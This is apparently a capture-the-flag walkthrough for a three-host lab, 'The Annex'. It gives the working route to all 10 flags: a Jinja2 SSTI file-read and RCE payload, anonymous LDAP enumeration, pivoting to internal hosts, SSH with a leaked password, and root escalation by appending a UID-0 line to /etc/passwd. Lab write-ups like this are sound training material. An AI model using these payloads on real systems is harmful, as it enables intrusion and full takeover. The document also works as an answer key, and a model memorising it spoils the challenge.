# The Annex — live-platform walkthrough

No bugs found — all 10 flags confirmed end to end across all 3 hosts
(gateway, publicly reachable; directory/LDAP and fileserver/SSH, both
internal-only, reached by pivoting through gateway).

**Flag 1** — HTML comment on `/`.

**Flag 2** — weak creds: `POST /login` with
`username=annex_staff&password=welcome2024`.

**Flag 3** — Jinja2 SSTI in `/welcome?name=...` (raw `render_template_string`
on user input). Use the RCE for everything below, not just flag 3:
```
/welcome?name={{ self.__init__.__globals__.__builtins__.open('/opt/gateway/secret/flag3.txt').read() }}
```
General RCE form used throughout:
`{{ self.__init__.__globals__.__builtins__.__import__('subprocess').check_output('<cmd>', shell=True) }}`

**Flags 4/5** — anonymous LDAP bind to the internal `directory` host
(resolves on the Docker network from inside gateway), via the SSTI RCE:
```
ldapsearch -x -H ldap://directory -b dc=halcyon,dc=local
```
Discloses flag 4 (`branch-note`), flag 5 + the `ops`/fileserver
password (`svc-fileserver` entry).

**Flag 6** — SSH pre-auth banner on `fileserver` (another internal-only
host, same RCE pivot): `ssh fileserver` (no login needed, banner shows
before auth).

**Flag 7** — SSH as `ops`/`<LDAP-leaked password>` on `fileserver`,
`cat flag7.txt`.

**Flags 8/9 + dossier passphrase** — `/etc/passwd` on `fileserver` is
world-writable (666) — but note **the containing `/etc/` directory is
NOT writable**, so in-place-rewrite tools (`sed -i`, most editors) fail
with "couldn't open temporary file" even though the vulnerability is
real; only append (`>>`) or read-modify-`cat >` into the existing inode
works. Append a second root-UID (0) account and `su` to it (not `ssh`
— sshd's `PermitRootLogin` blocks any UID-0 login regardless of
username):
```
HASH=$(openssl passwd -1 <anypassword>)
echo "pwned:$HASH:0:0:root:/root:/bin/bash" >> /etc/passwd
echo <anypassword> | su pwned -c 'cat /root/flag8.txt /root/audit.log'
```
`audit.log` contains flag 9 and the dossier recovery passphrase.

**Flag 10** — same root shell, decrypt `/root/dossier.enc` with that
passphrase: `python3 /opt/shared/flagcrypto.py decrypt "<passphrase>" /root/dossier.enc -`.

All 10 values cross-checked against the platform's HMAC formula —
exact match for every flag.
